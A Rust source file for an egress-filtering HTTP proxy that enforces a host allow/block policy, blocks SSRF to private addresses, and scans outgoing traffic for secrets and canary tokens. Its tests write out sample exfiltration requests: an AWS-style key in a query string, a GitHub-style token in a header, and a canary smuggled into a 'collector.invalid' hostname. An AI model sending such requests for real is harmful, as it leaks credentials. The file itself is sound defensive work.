//! The network gate: an HTTP proxy on a Unix socket.
//!
//! CONNECT and plain HTTP are decided by host name (or address/CIDR) using the
//! policy. Before anything is resolved or sent, hostnames/URLs, headers, the
//! initial CONNECT bytes and plain-HTTP bodies are scanned for canary tokens
//! and real secret patterns. The proxy resolves names itself and refuses
//! loopback / private / link-local targets unless an exact literal allow entry
//! names them (local tests only), so a hostname cannot rebind or SSRF into
//! host services.

use crate::policy::{Policy, Verdict, normalize_host};
use crate::secret_scan::{Finding, Scanner};
use std::io::{self, Read, Write};
use std::net::{IpAddr, SocketAddr, TcpStream, ToSocketAddrs};
use std::os::unix::net::{UnixListener, UnixStream};
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Arc, Mutex};
use std::thread::JoinHandle;
use std::time::Duration;

const MAX_BODY: usize = 16 * 1024 * 1024;

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct DecisionEvent {
    pub host: String,
    pub verdict: Verdict,
    pub rule: String,
}

pub struct ProxyHandle {
    pub path: PathBuf,
    stop: Arc<AtomicBool>,
    accept: Option<JoinHandle<()>>,
}

impl ProxyHandle {
    pub fn stop(&mut self) {
        self.stop.store(true, Ordering::SeqCst);
        if let Some(t) = self.accept.take() {
            let _ = t.join();
        }
        let _ = std::fs::remove_file(&self.path);
    }
}

impl Drop for ProxyHandle {
    fn drop(&mut self) {
        self.stop();
    }
}

pub fn start(
    socket_path: &Path,
    policy: Policy,
    scanner: Scanner,
    events: Arc<Mutex<Vec<DecisionEvent>>>,
) -> io::Result<ProxyHandle> {
    let _ = std::fs::remove_file(socket_path);
    if let Some(parent) = socket_path.parent() {
        std::fs::create_dir_all(parent)?;
    }
    let listener = UnixListener::bind(socket_path)?;
    listener.set_nonblocking(true)?;
    use std::os::unix::fs::PermissionsExt;
    let _ = std::fs::set_permissions(socket_path, std::fs::Permissions::from_mode(0o600));
    let stop = Arc::new(AtomicBool::new(false));
    let stop_thread = stop.clone();
    let path = socket_path.to_path_buf();
    let accept = std::thread::spawn(move || {
        while !stop_thread.load(Ordering::SeqCst) {
            match listener.accept() {
                Ok((stream, _)) => {
                    let policy = policy.clone();
                    let scanner = scanner.clone();
                    let events = events.clone();
                    std::thread::spawn(move || {
                        let _ = handle_client(stream, &policy, &scanner, &events);
                    });
                }
                Err(e) if e.kind() == io::ErrorKind::WouldBlock => {
                    std::thread::sleep(Duration::from_millis(10));
                }
                Err(_) => std::thread::sleep(Duration::from_millis(20)),
            }
        }
    });
    Ok(ProxyHandle {
        path,
        stop,
        accept: Some(accept),
    })
}

fn handle_client(
    mut client: UnixStream,
    policy: &Policy,
    scanner: &Scanner,
    events: &Arc<Mutex<Vec<DecisionEvent>>>,
) -> io::Result<()> {
    client.set_read_timeout(Some(Duration::from_secs(60)))?;
    client.set_write_timeout(Some(Duration::from_secs(60)))?;
    let (head, rest) = read_headers(&mut client)?;
    let mut lines = head.split("\r\n");
    let Some(first) = lines.next() else {
        return write_response(&mut client, 400, "Bad Request", "empty request\n");
    };
    let mut parts = first.split_whitespace();
    let (Some(method), Some(target), Some(_version)) = (parts.next(), parts.next(), parts.next())
    else {
        return write_response(&mut client, 400, "Bad Request", "bad request line\n");
    };
    if method.eq_ignore_ascii_case("CONNECT") {
        return handle_connect(client, target, &head, &rest, policy, scanner, events);
    }
    handle_http(
        client, method, target, &head, &rest, policy, scanner, events,
    )
}

fn reject_secret(
    client: &mut UnixStream,
    events: &Arc<Mutex<Vec<DecisionEvent>>>,
    host_log: &str,
    finding: &Finding,
) -> io::Result<()> {
    let rule = finding.rule();
    record(events, host_log.to_string(), Verdict::Block, rule.clone());
    write_response(
        client,
        403,
        "Forbidden",
        &format!("blocked by guard: outgoing secret ({rule})\n"),
    )
}

fn handle_connect(
    mut client: UnixStream,
    target: &str,
    head: &str,
    rest: &[u8],
    policy: &Policy,
    scanner: &Scanner,
    events: &Arc<Mutex<Vec<DecisionEvent>>>,
) -> io::Result<()> {
    let (host_raw, port) = match split_authority(target, 443) {
        Ok(v) => v,
        Err(e) => {
            record(
                events,
                "<invalid>".into(),
                Verdict::Block,
                "invalid-host".into(),
            );
            return write_response(&mut client, 400, "Bad Request", &format!("bad host: {e}\n"));
        }
    };
    let host_secret = scanner.scan_text(&host_raw);
    if let Some(f) = host_secret
        .clone()
        .or_else(|| scanner.scan_text(head))
        .or_else(|| scanner.scan_bytes(rest))
    {
        let log_host = if host_secret.is_some() {
            "<redacted>".to_string()
        } else {
            normalize_host(&host_raw).unwrap_or_else(|_| "<invalid>".into())
        };
        return reject_secret(&mut client, events, &log_host, &f);
    }
    let host = match normalize_host(&host_raw) {
        Ok(h) => h,
        Err(_) => {
            record(
                events,
                "<invalid>".into(),
                Verdict::Block,
                "invalid-host".into(),
            );
            return write_response(&mut client, 400, "Bad Request", "bad host\n");
        }
    };
    let dec = policy.decide_network(&host);
    if dec.verdict != Verdict::Allow {
        record(events, host.clone(), dec.verdict, dec.rule.clone());
        return write_response(
            &mut client,
            403,
            "Forbidden",
            &format!("blocked by guard: {host} ({})\n", dec.rule),
        );
    }
    let addrs = match checked_addrs(&host, port, policy) {
        Ok(a) => a,
        Err(e) => {
            record(events, host.clone(), Verdict::Block, e.rule.clone());
            return write_response(
                &mut client,
                403,
                "Forbidden",
                &format!("blocked by guard: {host} ({})\n", e.rule),
            );
        }
    };
    let upstream = match connect_any(&addrs) {
        Ok(s) => s,
        Err(e) => {
            record(events, host.clone(), Verdict::Allow, dec.rule.clone());
            return write_response(
                &mut client,
                502,
                "Bad Gateway",
                &format!("upstream {host}:{port}: {e}\n"),
            );
        }
    };
    record(events, host.clone(), Verdict::Allow, dec.rule.clone());
    client.write_all(b"HTTP/1.1 200 Connection Established\r\n\r\n")?;
    if !rest.is_empty() {
        let mut up = upstream.try_clone()?;
        up.write_all(rest)?;
    }
    tunnel(client, upstream)
}

#[allow(clippy::too_many_arguments)]
fn handle_http(
    mut client: UnixStream,
    method: &str,
    target: &str,
    head: &str,
    rest: &[u8],
    policy: &Policy,
    scanner: &Scanner,
    events: &Arc<Mutex<Vec<DecisionEvent>>>,
) -> io::Result<()> {
    // Plain HTTP: absolute-form URI.
    let Some(rest_target) = target
        .strip_prefix("http://")
        .or_else(|| target.strip_prefix("HTTP://"))
    else {
        return write_response(
            &mut client,
            400,
            "Bad Request",
            "guard proxy expects an http:// URL or CONNECT\n",
        );
    };
    let (authority, path) = match rest_target.find('/') {
        Some(i) => (&rest_target[..i], &rest_target[i..]),
        None => (rest_target, "/"),
    };
    let (host_raw, port) = match split_authority(authority, 80) {
        Ok(v) => v,
        Err(e) => {
            record(
                events,
                "<invalid>".into(),
                Verdict::Block,
                "invalid-host".into(),
            );
            return write_response(&mut client, 400, "Bad Request", &format!("bad host: {e}\n"));
        }
    };
    let host_secret = scanner.scan_text(&host_raw);
    if let Some(f) = host_secret
        .clone()
        .or_else(|| scanner.scan_text(head))
        .or_else(|| scanner.scan_bytes(rest))
    {
        let log_host = if host_secret.is_some() {
            "<redacted>".to_string()
        } else {
            normalize_host(&host_raw).unwrap_or_else(|_| "<invalid>".into())
        };
        return reject_secret(&mut client, events, &log_host, &f);
    }
    let host = match normalize_host(&host_raw) {
        Ok(h) => h,
        Err(_) => {
            record(
                events,
                "<invalid>".into(),
                Verdict::Block,
                "invalid-host".into(),
            );
            return write_response(&mut client, 400, "Bad Request", "bad host\n");
        }
    };
    let dec = policy.decide_network(&host);
    if dec.verdict != Verdict::Allow {
        record(events, host.clone(), dec.verdict, dec.rule.clone());
        return write_response(
            &mut client,
            403,
            "Forbidden",
            &format!("blocked by guard: {host} ({})\n", dec.rule),
        );
    }

    let addrs = match checked_addrs(&host, port, policy) {
        Ok(a) => a,
        Err(e) => {
            record(events, host.clone(), Verdict::Block, e.rule.clone());
            return write_response(
                &mut client,
                403,
                "Forbidden",
                &format!("blocked by guard: {host} ({})\n", e.rule),
            );
        }
    };

    let mut content_length: Option<usize> = None;
    let mut chunked = false;
    let mut expect_continue = false;
    let header_lines: Vec<&str> = head
        .split("\r\n")
        .skip(1)
        .filter(|l| !l.is_empty())
        .collect();
    for line in &header_lines {
        let Some((name, value)) = line.split_once(':') else {
            continue;
        };
        let lname = name.trim().to_ascii_lowercase();
        let value = value.trim();
        match lname.as_str() {
            "content-length" => {
                content_length = match value.parse::<usize>() {
                    Ok(n) => Some(n),
                    Err(_) => {
                        record(
                            events,
                            host.clone(),
                            Verdict::Block,
                            "bad-content-length".into(),
                        );
                        return write_response(
                            &mut client,
                            400,
                            "Bad Request",
                            "bad content-length\n",
                        );
                    }
                };
            }
            "transfer-encoding" if value.to_ascii_lowercase().contains("chunked") => {
                chunked = true;
            }
            "expect" if value.to_ascii_lowercase().contains("100-continue") => {
                expect_continue = true;
            }
            _ => {}
        }
    }
    if expect_continue {
        client.write_all(b"HTTP/1.1 100 Continue\r\n\r\n")?;
    }
    let body = match read_body(&mut client, rest, content_length, chunked) {
        Ok(b) => b,
        Err(BodyError::TooLarge) => {
            record(
                events,
                host.clone(),
                Verdict::Block,
                "body-too-large".into(),
            );
            return write_response(
                &mut client,
                413,
                "Payload Too Large",
                "blocked by guard: request body too large to scan\n",
            );
        }
        Err(BodyError::Io) => {
            record(events, host.clone(), Verdict::Block, "bad-body".into());
            return write_response(&mut client, 400, "Bad Request", "bad request body\n");
        }
    };
    if let Some(f) = scanner.scan_bytes(&body) {
        return reject_secret(&mut client, events, &host, &f);
    }

    let mut upstream = match connect_any(&addrs) {
        Ok(s) => s,
        Err(e) => {
            record(events, host.clone(), Verdict::Allow, dec.rule.clone());
            return write_response(
                &mut client,
                502,
                "Bad Gateway",
                &format!("upstream {host}:{port}: {e}\n"),
            );
        }
    };
    record(events, host.clone(), Verdict::Allow, dec.rule.clone());
    let mut out = format!("{method} {path} HTTP/1.1\r\n");
    let mut saw_connection = false;
    for line in header_lines {
        let lower = line.to_ascii_lowercase();
        if lower.starts_with("proxy-connection:") || lower.starts_with("proxy-authorization:") {
            continue;
        }
        if lower.starts_with("connection:") {
            saw_connection = true;
            out.push_str("Connection: close\r\n");
            continue;
        }
        if lower.starts_with("expect:") {
            continue;
        }
        if chunked && lower.starts_with("transfer-encoding:") {
            continue;
        }
        out.push_str(line);
        out.push_str("\r\n");
    }
    if chunked {
        out.push_str(&format!("Content-Length: {}\r\n", body.len()));
    }
    if !saw_connection {
        out.push_str("Connection: close\r\n");
    }
    out.push_str("\r\n");
    upstream.write_all(out.as_bytes())?;
    if !body.is_empty() {
        upstream.write_all(&body)?;
    }
    let _ = io::copy(&mut upstream, &mut client);
    let _ = client.shutdown(std::net::Shutdown::Write);
    Ok(())
}

enum BodyError {
    TooLarge,
    Io,
}

fn read_body(
    client: &mut UnixStream,
    rest: &[u8],
    content_length: Option<usize>,
    chunked: bool,
) -> Result<Vec<u8>, BodyError> {
    if chunked {
        let mut r = PrefixReader {
            client,
            prefix: rest.to_vec(),
            pos: 0,
        };
        return read_chunked(&mut r);
    }
    match content_length {
        Some(n) => {
            if n > MAX_BODY {
                return Err(BodyError::TooLarge);
            }
            let mut body = Vec::with_capacity(n.min(1024 * 1024));
            let take = rest.len().min(n);
            body.extend_from_slice(&rest[..take]);
            while body.len() < n {
                let want = (n - body.len()).min(64 * 1024);
                let start = body.len();
                body.resize(start + want, 0);
                client
                    .read_exact(&mut body[start..])
                    .map_err(|_| BodyError::Io)?;
            }
            Ok(body)
        }
        None => Ok(Vec::new()),
    }
}

struct PrefixReader<'a> {
    client: &'a mut UnixStream,
    prefix: Vec<u8>,
    pos: usize,
}

impl Read for PrefixReader<'_> {
    fn read(&mut self, buf: &mut [u8]) -> io::Result<usize> {
        if self.pos < self.prefix.len() {
            let n = (self.prefix.len() - self.pos).min(buf.len());
            buf[..n].copy_from_slice(&self.prefix[self.pos..self.pos + n]);
            self.pos += n;
            return Ok(n);
        }
        self.client.read(buf)
    }
}

fn read_crlf_line(r: &mut PrefixReader) -> Result<String, BodyError> {
    let mut line = Vec::new();
    loop {
        let mut b = [0u8; 1];
        let n = r.read(&mut b).map_err(|_| BodyError::Io)?;
        if n == 0 {
            return Err(BodyError::Io);
        }
        line.push(b[0]);
        if line.len() > 1024 {
            return Err(BodyError::TooLarge);
        }
        if line.ends_with(b"\r\n") {
            break;
        }
    }
    String::from_utf8(line[..line.len() - 2].to_vec()).map_err(|_| BodyError::Io)
}

fn read_chunked(r: &mut PrefixReader) -> Result<Vec<u8>, BodyError> {
    let mut body = Vec::new();
    loop {
        let line = read_crlf_line(r)?;
        let size_str = line.split(';').next().unwrap_or("").trim();
        let size = usize::from_str_radix(size_str, 16).map_err(|_| BodyError::Io)?;
        if size == 0 {
            loop {
                let t = read_crlf_line(r)?;
                if t.is_empty() {
                    break;
                }
            }
            break;
        }
        if body.len() + size > MAX_BODY {
            return Err(BodyError::TooLarge);
        }
        let start = body.len();
        body.resize(start + size, 0);
        r.read_exact(&mut body[start..])
            .map_err(|_| BodyError::Io)?;
        let mut crlf = [0u8; 2];
        r.read_exact(&mut crlf).map_err(|_| BodyError::Io)?;
        if crlf != *b"\r\n" {
            return Err(BodyError::Io);
        }
    }
    Ok(body)
}

fn record(events: &Arc<Mutex<Vec<DecisionEvent>>>, host: String, verdict: Verdict, rule: String) {
    if let Ok(mut v) = events.lock() {
        v.push(DecisionEvent {
            host,
            verdict,
            rule,
        });
    }
}

fn read_headers(s: &mut UnixStream) -> io::Result<(String, Vec<u8>)> {
    let mut buf = Vec::new();
    let mut chunk = [0u8; 4096];
    loop {
        if let Some(pos) = find_subslice(&buf, b"\r\n\r\n") {
            let head = String::from_utf8_lossy(&buf[..pos]).into_owned();
            let rest = buf[pos + 4..].to_vec();
            return Ok((head, rest));
        }
        if buf.len() > 64 * 1024 {
            return Err(io::Error::new(
                io::ErrorKind::InvalidData,
                "headers too large",
            ));
        }
        let n = s.read(&mut chunk)?;
        if n == 0 {
            if buf.is_empty() {
                return Err(io::Error::new(io::ErrorKind::UnexpectedEof, "empty"));
            }
            let head = String::from_utf8_lossy(&buf).into_owned();
            return Ok((head, Vec::new()));
        }
        buf.extend_from_slice(&chunk[..n]);
    }
}

fn find_subslice(hay: &[u8], needle: &[u8]) -> Option<usize> {
    hay.windows(needle.len()).position(|w| w == needle)
}

fn write_response(s: &mut UnixStream, code: u16, reason: &str, body: &str) -> io::Result<()> {
    let msg = format!(
        "HTTP/1.1 {code} {reason}\r\nContent-Type: text/plain\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
        body.len()
    );
    s.write_all(msg.as_bytes())?;
    let _ = s.flush();
    Ok(())
}

fn split_authority(authority: &str, default_port: u16) -> Result<(String, u16), String> {
    let a = authority.trim();
    if a.is_empty() {
        return Err("empty authority".into());
    }
    if let Some(rest) = a.strip_prefix('[') {
        let Some(end) = rest.find(']') else {
            return Err("unclosed IPv6 bracket".into());
        };
        let host = &rest[..end];
        let after = &rest[end + 1..];
        let port = if after.is_empty() {
            default_port
        } else if let Some(p) = after.strip_prefix(':') {
            p.parse().map_err(|_| "bad port".to_string())?
        } else {
            return Err("bad authority".into());
        };
        return Ok((host.to_string(), port));
    }
    match a.rsplit_once(':') {
        Some((h, p)) if !h.contains(':') => {
            let port: u16 = p.parse().map_err(|_| "bad port".to_string())?;
            Ok((h.to_string(), port))
        }
        _ => Ok((a.to_string(), default_port)),
    }
}

struct SsrfBlock {
    rule: String,
}

fn checked_addrs(host: &str, port: u16, policy: &Policy) -> Result<Vec<SocketAddr>, SsrfBlock> {
    let mut addrs: Vec<SocketAddr> = Vec::new();
    if let Ok(ip) = host.parse::<IpAddr>() {
        addrs.push(SocketAddr::new(ip, port));
    } else {
        let resolved = (host, port).to_socket_addrs().map_err(|e| SsrfBlock {
            rule: format!("dns:{e}"),
        })?;
        addrs.extend(resolved);
    }
    if addrs.is_empty() {
        return Err(SsrfBlock {
            rule: "dns:empty".into(),
        });
    }
    let explicit_local = host == "localhost" && policy.allowed_exact("localhost");
    for a in &addrs {
        if let Some(dec) = policy.decide_address(a.ip())
            && dec.verdict != Verdict::Allow
        {
            return Err(SsrfBlock { rule: dec.rule });
        }
        if is_private(a.ip()) {
            let explicit_ip = host.parse::<IpAddr>().is_ok() && policy.allowed_exact(host);
            if !explicit_local && !explicit_ip {
                return Err(SsrfBlock {
                    rule: "ssrf:private-target".into(),
                });
            }
        }
    }
    Ok(addrs)
}

fn connect_any(addrs: &[SocketAddr]) -> io::Result<TcpStream> {
    let mut last = None;
    for a in addrs {
        match TcpStream::connect_timeout(a, Duration::from_secs(10)) {
            Ok(s) => {
                let _ = s.set_nodelay(true);
                return Ok(s);
            }
            Err(e) => last = Some(e),
        }
    }
    Err(last.unwrap_or_else(|| io::Error::other("no address")))
}

pub fn is_private(ip: IpAddr) -> bool {
    match ip {
        IpAddr::V4(v4) => {
            let o = v4.octets();
            v4.is_loopback()
                || v4.is_private()
                || v4.is_link_local()
                || v4.is_broadcast()
                || v4.is_multicast()
                || v4.is_unspecified()
                || o[0] == 0
                || (o[0] == 100 && (o[1] & 0xc0) == 64)
                || (o[0] == 192 && o[1] == 0 && o[2] == 0)
                || (o[0] == 198 && (o[1] & 0xfe) == 18)
                || o[0] >= 240
        }
        IpAddr::V6(v6) => {
            if let Some(v4) = v6.to_ipv4_mapped() {
                return is_private(IpAddr::V4(v4));
            }
            let s = v6.segments();
            v6.is_loopback()
                || v6.is_unspecified()
                || v6.is_multicast()
                || (s[0] & 0xfe00) == 0xfc00
                || (s[0] & 0xffc0) == 0xfe80
                || (s[0] == 0x0064 && s[1] == 0xff9b)
        }
    }
}

fn tunnel(mut a: UnixStream, mut b: TcpStream) -> io::Result<()> {
    let mut a2 = a.try_clone()?;
    let mut b2 = b.try_clone()?;
    let t = std::thread::spawn(move || {
        let _ = io::copy(&mut a2, &mut b2);
        let _ = b2.shutdown(std::net::Shutdown::Write);
    });
    let _ = io::copy(&mut b, &mut a);
    let _ = a.shutdown(std::net::Shutdown::Write);
    let _ = t.join();
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::io::BufRead;
    use std::net::TcpListener;
    use std::os::unix::net::UnixStream;

    fn test_policy(allow_local: bool) -> Policy {
        let d = tempfile::tempdir().unwrap();
        let f = d.path().join("guard.toml");
        std::fs::write(
            &f,
            if allow_local {
                "[network]\nallow = [\"127.0.0.1\"]\n"
            } else {
                "[network]\nallow = [\"example.invalid\"]\n"
            },
        )
        .unwrap();
        Policy::load(Some(&f), None).unwrap()
    }

    #[test]
    fn allowed_connect_reaches_local_server_and_blocked_is_403() {
        let d = tempfile::tempdir().unwrap();
        let sock = d.path().join("proxy.sock");
        let events = Arc::new(Mutex::new(Vec::new()));
        let mut h = start(&sock, test_policy(true), Scanner::default(), events.clone()).unwrap();

        // Local echo server.
        let srv = TcpListener::bind("127.0.0.1:0").unwrap();
        let port = srv.local_addr().unwrap().port();
        std::thread::spawn(move || {
            if let Ok((mut s, _)) = srv.accept() {
                let mut b = [0u8; 8];
                if let Ok(n) = s.read(&mut b) {
                    let _ = s.write_all(&b[..n]);
                }
            }
        });
        let mut c = UnixStream::connect(&sock).unwrap();
        write!(
            c,
            "CONNECT 127.0.0.1:{port} HTTP/1.1\r\nHost: 127.0.0.1\r\n\r\n"
        )
        .unwrap();
        let mut r = std::io::BufReader::new(c.try_clone().unwrap());
        let mut line = String::new();
        r.read_line(&mut line).unwrap();
        assert!(line.starts_with("HTTP/1.1 200"), "{line}");
        loop {
            let mut l = String::new();
            r.read_line(&mut l).unwrap();
            if l == "\r\n" || l.is_empty() {
                break;
            }
        }
        c.write_all(b"hello").unwrap();
        let mut got = [0u8; 5];
        r.read_exact(&mut got).unwrap();
        assert_eq!(&got, b"hello");

        let mut c2 = UnixStream::connect(&sock).unwrap();
        write!(c2, "CONNECT evil.example:443 HTTP/1.1\r\n\r\n").unwrap();
        let mut s = String::new();
        c2.read_to_string(&mut s).unwrap();
        assert!(s.starts_with("HTTP/1.1 403"), "{s}");
        assert!(s.contains("default:block"), "{s}");

        h.stop();
        let evs = events.lock().unwrap();
        assert!(
            evs.iter()
                .any(|e| e.host == "127.0.0.1" && e.verdict == Verdict::Allow)
        );
        assert!(
            evs.iter()
                .any(|e| e.host == "evil.example" && e.verdict == Verdict::Block)
        );
    }

    #[test]
    fn private_hostname_is_blocked_even_if_allowlisted_by_name() {
        let p = test_policy(false);
        let e = checked_addrs("localhost", 80, &p).unwrap_err();
        assert_eq!(e.rule, "ssrf:private-target");
    }

    #[test]
    fn plain_http_is_forwarded_and_rewritten() {
        let d = tempfile::tempdir().unwrap();
        let sock = d.path().join("proxy.sock");
        let events = Arc::new(Mutex::new(Vec::new()));
        let mut h = start(&sock, test_policy(true), Scanner::default(), events).unwrap();
        let srv = TcpListener::bind("127.0.0.1:0").unwrap();
        let port = srv.local_addr().unwrap().port();
        std::thread::spawn(move || {
            if let Ok((mut s, _)) = srv.accept() {
                let mut buf = [0u8; 1024];
                let n = s.read(&mut buf).unwrap_or(0);
                let req = String::from_utf8_lossy(&buf[..n]).into_owned();
                assert!(req.starts_with("GET /hello HTTP/1.1"), "{req}");
                let _ = s.write_all(
                    b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\nConnection: close\r\n\r\nok",
                );
            }
        });
        let mut c = UnixStream::connect(&sock).unwrap();
        write!(
            c,
            "GET http://127.0.0.1:{port}/hello HTTP/1.1\r\nHost: 127.0.0.1:{port}\r\nProxy-Connection: keep-alive\r\n\r\n"
        )
        .unwrap();
        let mut s = String::new();
        c.read_to_string(&mut s).unwrap();
        assert!(s.starts_with("HTTP/1.1 200 OK"), "{s}");
        assert!(s.ends_with("ok"), "{s}");
        h.stop();
    }

    #[test]
    fn secrets_and_canaries_are_blocked_before_the_server_and_never_logged() {
        let d = tempfile::tempdir().unwrap();
        let sock = d.path().join("proxy.sock");
        let events = Arc::new(Mutex::new(Vec::new()));
        let canary = "guard-canary-0123456789abcdef0123456789abcdef";
        let scanner = Scanner::new(&[canary.into()]);
        let mut h = start(&sock, Policy::loopback_only(), scanner, events.clone()).unwrap();
        let srv = TcpListener::bind("127.0.0.1:0").unwrap();
        srv.set_nonblocking(true).unwrap();
        let port = srv.local_addr().unwrap().port();
        let hits = Arc::new(Mutex::new(Vec::<String>::new()));
        let hits2 = hits.clone();
        let stop = Arc::new(AtomicBool::new(false));
        let stop2 = stop.clone();
        let t = std::thread::spawn(move || {
            while !stop2.load(Ordering::SeqCst) {
                match srv.accept() {
                    Ok((mut s, _)) => {
                        let mut buf = [0u8; 4096];
                        let n = s.read(&mut buf).unwrap_or(0);
                        if let Ok(mut v) = hits2.lock() {
                            v.push(String::from_utf8_lossy(&buf[..n]).into_owned());
                        }
                        let _ = s.write_all(
                            b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\nConnection: close\r\n\r\nok",
                        );
                    }
                    Err(ref e) if e.kind() == io::ErrorKind::WouldBlock => {
                        std::thread::sleep(Duration::from_millis(5));
                    }
                    Err(_) => break,
                }
            }
        });

        let request = |req: &str| -> String {
            let mut c = UnixStream::connect(&sock).unwrap();
            c.write_all(req.as_bytes()).unwrap();
            let mut s = String::new();
            let _ = c.read_to_string(&mut s);
            s
        };
        // Harmless request goes through.
        let ok = request(&format!(
            "GET http://127.0.0.1:{port}/ok HTTP/1.1\r\nHost: 127.0.0.1:{port}\r\n\r\n"
        ));
        assert!(ok.starts_with("HTTP/1.1 200"), "{ok}");
        // Secret in query string, percent-encoded secret, canary in header/body/URL,
        // and canary in a hostname are all blocked.
        let cases = [
            format!(
                "GET http://127.0.0.1:{port}/leak?key=AKIAIOSFODNN7EXAMPLE HTTP/1.1\r\nHost: 127.0.0.1:{port}\r\n\r\n"
            ),
            format!(
                "GET http://127.0.0.1:{port}/leak?key=AKIA%49OSFODNN7EXAMPLE HTTP/1.1\r\nHost: 127.0.0.1:{port}\r\n\r\n"
            ),
            format!(
                "POST http://127.0.0.1:{port}/upload HTTP/1.1\r\nHost: 127.0.0.1:{port}\r\nContent-Length: {}\r\n\r\n{canary}",
                canary.len()
            ),
            format!("CONNECT {canary}.collector.invalid:443 HTTP/1.1\r\n\r\n"),
            format!(
                "GET http://127.0.0.1:{port}/leak HTTP/1.1\r\nHost: 127.0.0.1:{port}\r\nX-Token: ghp_0123456789abcdefghijklmnopqrstuvwxyz012345\r\n\r\n"
            ),
        ];
        for req in &cases {
            let resp = request(req);
            assert!(resp.starts_with("HTTP/1.1 403"), "{resp}");
            assert!(resp.contains("outgoing secret"), "{resp}");
        }
        stop.store(true, Ordering::SeqCst);
        t.join().unwrap();
        h.stop();
        let hits = hits.lock().unwrap();
        assert_eq!(
            hits.len(),
            1,
            "only the harmless request reached the server"
        );
        assert!(hits[0].contains("/ok"));
        assert!(
            hits.iter()
                .all(|h| !h.contains(canary) && !h.contains("AKIA"))
        );
        let evs = events.lock().unwrap();
        assert!(evs.iter().any(|e| e.rule == "secret:aws-access-key"));
        assert!(evs.iter().any(|e| e.rule == "theft:canary"));
        assert!(evs.iter().any(|e| e.rule == "secret:github-token"));
        assert!(
            evs.iter()
                .all(|e| !e.host.contains(canary) && !e.host.contains("AKIA"))
        );
        assert!(evs.iter().any(|e| e.host == "<redacted>"));
        assert!(
            evs.iter()
                .all(|e| !e.rule.contains("AKIA") && !e.rule.contains(canary))
        );
    }

    #[test]
    fn address_block_rule_overrides_host_allow() {
        let d = tempfile::tempdir().unwrap();
        let f = d.path().join("guard.toml");
        std::fs::write(
            &f,
            "[network]\nallow = [\"127.0.0.1\"]\nblock = [\"127.0.0.0/8\"]\n",
        )
        .unwrap();
        let p = Policy::load(Some(&f), None).unwrap();
        assert_eq!(p.decide_network("127.0.0.1").verdict, Verdict::Block);
        let e = checked_addrs("127.0.0.1", 80, &p).unwrap_err();
        assert_eq!(e.rule, "block:127.0.0.0/8");
    }
}
